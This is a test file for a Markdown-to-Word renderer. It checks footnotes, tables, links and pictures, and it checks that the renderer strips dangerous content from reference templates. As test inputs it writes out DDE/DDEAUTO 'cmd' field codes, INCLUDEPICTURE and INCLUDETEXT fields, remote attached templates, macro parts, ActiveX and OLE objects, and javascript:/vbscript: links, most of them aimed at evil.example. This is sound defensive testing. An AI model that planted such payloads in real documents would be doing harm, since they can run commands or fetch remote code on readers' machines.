/**
 * Files Word refused, or opened with the wrong thing in them.
 *
 * `render` in the helpers checks every output against the rules Word enforces, so a test here
 * may only need to produce the document that used to break.
 */
import { describe, it, expect } from "vitest";
import { OpcPackage, attr, childElements, childrenNamed, descendantsNamed, parseRelationships, textOf } from "@markforge/ooxml";
import { base64 } from "@markforge/ir";
import { renderDocx } from "../src/index.js";
import { docOf, p, render, text, wordTemplate } from "./helpers.js";

const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==";
const withPicture = (...children: Parameters<typeof docOf>): ReturnType<typeof docOf> => {
  const doc = docOf(...children);
  doc.resources = { r0: { resourceId: "r0", mediaType: "image/png", contentHash: "0", byteLength: 70, data: PNG, widthPx: 100, heightPx: 50 } };
  return doc;
};
const picture = { type: "image", resourceId: "r0", alt: "A dot" };

describe("notes", () => {
  it("repeats the number of a note cited twice instead of citing it again", () => {
    const r = render("One[^a] and two[^b], one again[^a].\n\n[^a]: First.\n[^b]: Second.\n");
    expect(descendantsNamed(r.body, "footnoteReference")).toHaveLength(2);
    expect(r.xml).toMatch(/NOTEREF _Ref_note_footnote_1 /);
    expect(r.xml).toContain('w:name="_Ref_note_footnote_1"');
    expect(r.paragraphs[0]!.text).toBe("One and two, one again1.");
  });

  it("registers a link in a note with the notes, not with the text", () => {
    const r = render("Text[^a] [outside](https://example.com/out).\n\n[^a]: See [this](https://example.com/in).\n");
    const targets = (part: string): string[] => [...parseRelationships(r.pkg, part).values()].filter((x) => x.targetMode === "External").map((x) => x.target);
    expect(targets("word/_rels/footnotes.xml.rels")).toEqual(["https://example.com/in"]);
    expect(targets("word/_rels/document.xml.rels")).toEqual(["https://example.com/out"]);
  });

  it("numbers the note where it is printed", () => {
    const r = render("Text[^a].\n\n[^a]: Note.\n");
    const note = childElements(r.pkg.xml("word/footnotes.xml")!).at(-1)!;
    expect(descendantsNamed(note, "footnoteRef")).toHaveLength(1);
  });

  it("writes a note cited only in another note there, and reports one that is never cited", () => {
    const r = render("Text[^a].\n\n[^a]: Outer[^b].\n[^b]: Inner words.\n[^c]: Nobody asks.\n");
    expect(textOf(r.pkg.xml("word/footnotes.xml")!)).toContain("Outer (Inner words.).");
    expect(r.diagnostics.map((d) => d.message).join("\n")).toMatch(/"c" is never cited/);
  });

  it("keeps endnotes apart from footnotes", () => {
    const r = render(docOf(
      p(text("a"), { type: "footnoteReference", identifier: "f" }, { type: "footnoteReference", identifier: "e" }),
      { type: "footnoteDefinition", identifier: "f", children: [p(text("foot"))] },
      { type: "footnoteDefinition", identifier: "e", kind: "endnote", children: [p(text("end"))] },
    ));
    expect(textOf(r.pkg.xml("word/footnotes.xml")!)).toContain("foot");
    expect(textOf(r.pkg.xml("word/endnotes.xml")!)).toContain("end");
  });
});

describe("one table of ids for the whole file", () => {
  it("does not confuse a picture with a link or a note that follows it", () => {
    const r = render(withPicture(
      p(picture), p({ type: "link", url: "https://example.com", children: [text("after")] }),
      p({ type: "footnoteReference", identifier: "n" }),
      { type: "footnoteDefinition", identifier: "n", children: [p(picture)] },
    ));
    const ids = [...parseRelationships(r.pkg, "word/_rels/document.xml.rels").values()].map((x) => x.target);
    expect(ids).toEqual(expect.arrayContaining(["media/image1.png", "https://example.com", "footnotes.xml"]));
    // The same picture twice is one file.
    expect(r.pkg.pathsUnder("word/media/")).toEqual(["word/media/image1.png"]);
  });
});

describe("tables", () => {
  it("ends a cell holding a table with a paragraph, and keeps two tables apart", () => {
    const cell = (...children: Parameters<typeof docOf>): object => ({ type: "tableCell", rowSpan: 1, colSpan: 1, isHeader: false, children });
    const table = (...children: Parameters<typeof docOf>): { type: string; children: never } => ({ type: "table", children: [{ type: "tableRow", children: [cell(...children)] }] as never });
    const r = render(docOf(table(table(text("inner"))), table(text("second"))));
    const top = childElements(r.body).map((e) => e.local);
    expect(top).toEqual(["tbl", "p", "tbl", "p", "sectPr"]);
    expect(r.paragraphs.filter((x) => x.style === "TableSeparator").every((x) => x.text === "")).toBe(true);
  });
});

describe("characters XML cannot hold", () => {
  it("removes terminal colours whole, and says so", () => {
    const r = render(docOf(p(text("\u001b[31mred\u001b[0m and \u0007bell"))));
    expect(r.paragraphs[0]!.text).toBe("red and bell");
    expect(r.diagnostics).toContainEqual(expect.objectContaining({ code: "MF-INPUT-0002", lossy: true }));
  });
});

describe("a reference document made in Word", () => {
  const source = "# Title\n\nA [link](https://example.com)[^n].\n\n1. one\n\n[^n]: Note.\n";

  it("becomes an ordinary document with its headers, footers, theme and numbering", () => {
    const r = render(source, { referenceDoc: wordTemplate() });
    expect(r.pkg.text("[Content_Types].xml")).toContain("wordprocessingml.document.main+xml");
    expect(r.pkg.text("[Content_Types].xml")).not.toContain("template");
    expect(r.pkg.pathsUnder("word/header")).toHaveLength(3);
    expect(r.pkg.has("word/theme/theme1.xml")).toBe(true);
    expect(descendantsNamed(r.body, "headerReference")).toHaveLength(3);
    // Its text is gone, and so is the note that belonged to it.
    expect(r.xml).not.toContain("Template sample");
    expect(textOf(r.pkg.xml("word/footnotes.xml")!)).not.toContain("Template footnote");
  });

  it("adds its lists after the template's and starts them at their own number", () => {
    const before = childrenNamed(OpcPackage.open(wordTemplate()).xml("word/numbering.xml")!, "num").length;
    const r = render(source, { referenceDoc: wordTemplate() });
    const nums = childrenNamed(r.pkg.xml("word/numbering.xml")!, "num");
    expect(nums).toHaveLength(before + 1);
    expect(r.paragraphs.find((x) => x.text === "one")!.number).toBe(`${attr(nums.at(-1)!, "numId")}:0`);
  });

  it("uses Word's own style names, and adds what is missing with the right kind", () => {
    const r = render("> quoted\n\n- item\n\n`code` [l](https://e.com)\n\n```\nx\n```\n", { referenceDoc: wordTemplate() });
    const styles = childElements(r.pkg.xml("word/styles.xml")!).filter((s) => s.local === "style");
    const kind = (id: string | undefined): string | undefined => attr(styles.find((s) => attr(s, "styleId") === id)!, "type");
    expect(r.paragraphs.find((x) => x.text === "quoted")!.style).toBe("Quote");
    expect(r.paragraphs.find((x) => x.text === "item")!.style).toBe("ListParagraph");
    expect([kind("SourceCode"), kind("VerbatimChar"), kind("Hyperlink")]).toEqual(["paragraph", "character", "character"]);
    // Built on the template's text style, so it keeps the template's font.
    const code = styles.find((s) => attr(s, "styleId") === "SourceCode")!;
    expect(attr(childrenNamed(code, "basedOn")[0]!, "val")).toBe("Normal");
    expect(r.diagnostics.filter((d) => d.lossy)).toEqual([]);
  });

  it("does not pass on who wrote the template or what it was called", () => {
    const r = render(source, { referenceDoc: wordTemplate() });
    const all = r.pkg.paths().filter((x) => x.startsWith("docProps/")).map((x) => r.pkg.text(x)).join("");
    expect(all).not.toMatch(/Example Author|Template sample title/);
  });

  it("leaves out macros and the link to another template, and says so", () => {
    const pkg = OpcPackage.open(wordTemplate());
    pkg.set("word/vbaProject.bin", new Uint8Array([1, 2, 3]));
    pkg.set("[Content_Types].xml", pkg.text("[Content_Types].xml")!.replace("<Default ", '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Default '));
    pkg.set("word/_rels/document.xml.rels", pkg.text("word/_rels/document.xml.rels")!.replace("</Relationships>", '<Relationship Id="rId99" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/></Relationships>'));
    pkg.set("word/settings.xml", pkg.text("word/settings.xml")!.replace("<w:zoom", '<w:attachedTemplate r:id="rId1"/><w:zoom'));
    pkg.set("word/_rels/settings.xml.rels", '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>');
    const r = render(source, { referenceDoc: pkg.toBytes() });
    expect(r.pkg.has("word/vbaProject.bin")).toBe(false);
    expect(r.pkg.paths().map((x) => r.pkg.text(x)).join("")).not.toContain("evil.example");
    expect(r.diagnostics).toContainEqual(expect.objectContaining({ code: "MF-RENDER-0012", message: expect.stringMatching(/macros.*another template/) as string }));
  });

  describe("with something in it that could act on its own", () => {
    const RELS = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
    const relationships = (...items: [string, string, string, boolean?][]): string =>
      `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${items.map(([id, kind, target, external]) =>
        `<Relationship Id="${id}" Type="${RELS}/${kind}" Target="${target}"${external ? ' TargetMode="External"' : ""}/>`).join("")}</Relationships>`;
    /** The Word template with this as the text of its running header. */
    const withHeader = (content: string, ...rels: [string, string, string, boolean?][]): Uint8Array => {
      const pkg = OpcPackage.open(wordTemplate());
      pkg.set("word/header2.xml", `<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="${RELS}" xmlns:q="${RELS}" xmlns:v="urn:schemas-microsoft-com:vml" xmlns:o="urn:schemas-microsoft-com:office:office" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><w:p>${content}</w:p></w:hdr>`);
      pkg.set("word/_rels/header2.xml.rels", relationships(...rels));
      pkg.set("word/media/own.png", new Uint8Array([1]));
      pkg.set("word/activeX/activeX1.xml", "<x/>");
      return pkg.toBytes();
    };
    const run = (inner: string): string => `<w:r>${inner}</w:r>`;
    const field = (code: string, shown = "shown"): string =>
      run('<w:fldChar w:fldCharType="begin"/>') + code + run('<w:fldChar w:fldCharType="separate"/>') + run(`<w:t>${shown}</w:t>`) + run('<w:fldChar w:fldCharType="end"/>');
    const code = (t: string): string => run(`<w:instrText>${t}</w:instrText>`);

    it.each<[string, string, [string, string, string, boolean?][]]>([
      ["a picture on the web", '<w:drawing><a:blip r:link="rId1"/></w:drawing>', [["rId1", "image", "https://evil.example/a.png", true]]],
      ["the same under another prefix", '<w:drawing><a:blip q:link="rId1"/></w:drawing>', [["rId1", "image", "https://evil.example/a.png", true]]],
      ["a picture named by an old drawing", '<w:pict><v:shape><v:imagedata src="https://evil.example/a.png" o:href="https://evil.example/b.png"/></v:shape></w:pict>', []],
      ["an object", '<w:object><o:OLEObject Type="Link" r:id="rId1"/></w:object>', [["rId1", "oleObject", "https://evil.example/x", true]]],
      ["a control", '<w:object><w:control r:id="rId1"/></w:object>', [["rId1", "control", "activeX/activeX1.xml"]]],
      ["another document", '<w:altChunk r:id="rId1"/>', [["rId1", "aFChunk", "activeX/activeX1.xml"]]],
      ["an unsafe link", '<w:hyperlink r:id="rId1"><w:r><w:t>text</w:t></w:r></w:hyperlink>', [["rId1", "hyperlink", "file://evil.example/x", true]]],
    ])("leaves out %s", (_name, content, rels) => {
      const r = render("x\n", { referenceDoc: withHeader(run("<w:t>Letterhead</w:t>") + content, ...rels) });
      const all = r.pkg.paths().map((x) => r.pkg.text(x)).join("");
      expect(all).not.toMatch(/evil\.example|OLEObject|activeX|altChunk|w:control/);
      expect(all).toContain("Letterhead");
      expect(r.diagnostics.filter((d) => d.code === "MF-RENDER-0012")).toHaveLength(1);
    });

    it.each([
      ["spelled plainly", field(code(' INCLUDEPICTURE "https://evil.example/a" \\d '))],
      ["in pieces", field(code(" INCLUDE") + code("PICTURE") + code(' "https://evil.example/a"'))],
      ["as a program", field(code("ddeauto cmd evil.example"))],
      ["behind a field that spells its name", field(field(code("QUOTE INCLUDE"), "INCLUDE") + code('PICTURE "evil.example"'))],
      ["inside a harmless one", field(code("IF 1=1 ") + field(code('INCLUDETEXT "evil.example"')))],
      ["in one element", '<w:fldSimple w:instr=" LINK Excel evil.example "><w:r><w:t>shown</w:t></w:r></w:fldSimple>'],
      ["left open", run('<w:fldChar w:fldCharType="begin"/>') + code("DDE evil.example") + run("<w:t>shown</w:t>")],
    ])("leaves out a field %s, and not what it showed", (_name, content) => {
      const r = render("x\n", { referenceDoc: withHeader(content) });
      const header = r.pkg.text("word/header2.xml")!;
      expect(header).not.toContain("evil.example");
      expect(header.match(/"begin"/g)?.length ?? 0).toBe(header.match(/"end"/g)?.length ?? 0);
      if (_name !== "left open") expect(header).toContain("shown");
    });

    it("keeps a picture of its own, an ordinary link and a page number", () => {
      const r = render("x\n", { referenceDoc: withHeader(
        '<w:r><w:drawing><a:blip r:embed="rId1"/></w:drawing></w:r><w:hyperlink r:id="rId2"><w:r><w:t>site</w:t></w:r></w:hyperlink>' + field(code(" PAGE ")),
        ["rId1", "image", "media/own.png"], ["rId2", "hyperlink", "https://example.com/", true],
      ) });
      expect(r.pkg.text("word/header2.xml")).toMatch(/r:embed="rId1"[\s\S]*r:id="rId2"[\s\S]* PAGE /);
      expect(r.pkg.has("word/media/own.png")).toBe(true);
      expect(r.diagnostics.filter((d) => d.code === "MF-RENDER-0012")).toEqual([]);
    });

    it("keeps of the settings what sets the page, and no web frames", () => {
      const pkg = OpcPackage.open(wordTemplate());
      pkg.set("word/settings.xml", pkg.text("word/settings.xml")!.replace("<w:zoom", '<w:updateFields w:val="1"/><w:saveThroughXslt r:id="rId1"/><w:zoom'));
      const r = render("x\n", { referenceDoc: pkg.toBytes() });
      expect(r.pkg.text("word/settings.xml")).toContain("compatibilityMode");
      expect(r.pkg.text("word/settings.xml")).not.toMatch(/updateFields|saveThroughXslt|rsid|w:view/);
      expect(r.pkg.has("word/webSettings.xml")).toBe(false);
    });

    it("cannot write markup of its own through a style's border", () => {
      const pkg = OpcPackage.open(wordTemplate());
      pkg.set("word/styles.xml", pkg.text("word/styles.xml")!.replace(/(w:styleId="Quote">[\s\S]*?<w:pPr>)/, '$1<w:pBdr><w:left w:val="single" w:sz="4" w:space="4" w:color="&quot;/&gt;&lt;w:evil/&gt;"/></w:pBdr>'));
      expect(render("> # a\n", { referenceDoc: pkg.toBytes() }).xml).not.toContain("<w:evil");
    });
  });

  it("uses the built-in look when the file cannot serve", () => {
    const pkg = OpcPackage.open(wordTemplate());
    pkg.set("word/document.xml", pkg.text("word/document.xml")!.replaceAll("http://schemas.openxmlformats.org/wordprocessingml/2006/main", "http://purl.oclc.org/ooxml/wordprocessingml/main"));
    const r = render(source, { referenceDoc: pkg.toBytes() });
    expect(r.diagnostics.find((d) => d.code === "MF-RENDER-0012")!.message).toMatch(/Strict/);
  });
});

describe("links", () => {
  it.each(["javascript:alert(1)", "java\nscript:alert(1)", " JavaScript:x", "file:///c:/secret", "vbscript:x", "\\\\server\\share", "data:text/html,x"])("writes %j as text", (url) => {
    const r = render(docOf(p({ type: "link", url, children: [text("label")] })));
    expect(r.paragraphs[0]!.text).toBe("label");
    expect(descendantsNamed(r.body, "hyperlink")).toEqual([]);
    expect(r.diagnostics.map((d) => d.code)).toContain("MF-RENDER-0010");
  });

  it.each([
    ["https://example.com/a?b=1&c=2#d", "https://example.com/a?b=1&c=2#d"],
    ["mailto:a@example.com", "mailto:a@example.com"],
    ["docs/set up.md", "docs/set%20up.md"],
    ["//example.com/x", "https://example.com/x"],
    ["https://example.com/{x}|%zz", "https://example.com/%7Bx%7D%7C%25zz"],
  ])("keeps %s", (url, target) => {
    const r = render(docOf(p({ type: "link", url, children: [text("label")] })));
    expect([...parseRelationships(r.pkg, "word/_rels/document.xml.rels").values()].map((x) => x.target)).toContain(target);
  });
});

describe("pictures", () => {
  const sizeOf = (r: ReturnType<typeof render>): number[] => {
    const extent = descendantsNamed(r.body, "extent")[0]!;
    return [Number(attr(extent, "cx")), Number(attr(extent, "cy"))];
  };
  const sized = (widthPx: number, heightPx: number, image: object = {}): ReturnType<typeof docOf> => {
    const doc = withPicture(p({ ...picture, ...image }));
    Object.assign(doc.resources!["r0"]!, { widthPx, heightPx });
    return doc;
  };

  it("shows a small one at its own size and shrinks a large one to the page, in proportion", () => {
    expect(sizeOf(render(sized(100, 50)))).toEqual([952500, 476250]);
    const [cx, cy] = sizeOf(render(sized(4000, 2000)));
    expect(cx).toBe(9360 * 635);
    expect(cx! / cy!).toBeCloseTo(2, 3);
    expect(sizeOf(render(sized(100, 9000)))[1]).toBeLessThanOrEqual(12960 * 635);
  });

  it("takes one side from the document and the other from the picture", () => {
    expect(sizeOf(render(sized(200, 100, { widthPx: 50 })))).toEqual([50 * 9525, 25 * 9525]);
  });

  it("carries the description, and shows the title as a caption", () => {
    const r = render(sized(10, 10, { title: "What it shows" }));
    expect(attr(descendantsNamed(r.body, "docPr")[0]!, "descr")).toBe("A dot");
    expect(r.paragraphs.map((x) => [x.style, x.text])).toEqual([["CaptionedFigure", ""], ["ImageCaption", "What it shows"]]);
  });

  it("gives an SVG the ordinary picture Word needs beside it", () => {
    const doc = withPicture(p(picture));
    Object.assign(doc.resources!["r0"]!, { mediaType: "image/svg+xml", data: base64(new TextEncoder().encode("<svg xmlns='http://www.w3.org/2000/svg'/>")) });
    const r = render(doc);
    expect(r.pkg.pathsUnder("word/media/").map((x) => x.split(".").at(-1)).sort()).toEqual(["png", "svg"]);
    expect(r.xml).toContain("svgBlip");
  });

  it("shows the description of one that could not be loaded, linked to where it is", () => {
    const r = render(docOf(p({ type: "image", url: "https://example.com/x.png", alt: "Chart" })));
    expect(r.paragraphs[0]!.text).toBe("Chart");
    expect(descendantsNamed(r.body, "hyperlink")).toHaveLength(1);
  });
});

it("writes the same bytes for the same input, with a template as without", () => {
  const doc = docOf(p(text("x")));
  for (const options of [{}, { referenceDoc: wordTemplate() }]) {
    expect(Buffer.from(renderDocx(doc, options).bytes)).toEqual(Buffer.from(renderDocx(doc, options).bytes));
  }
});
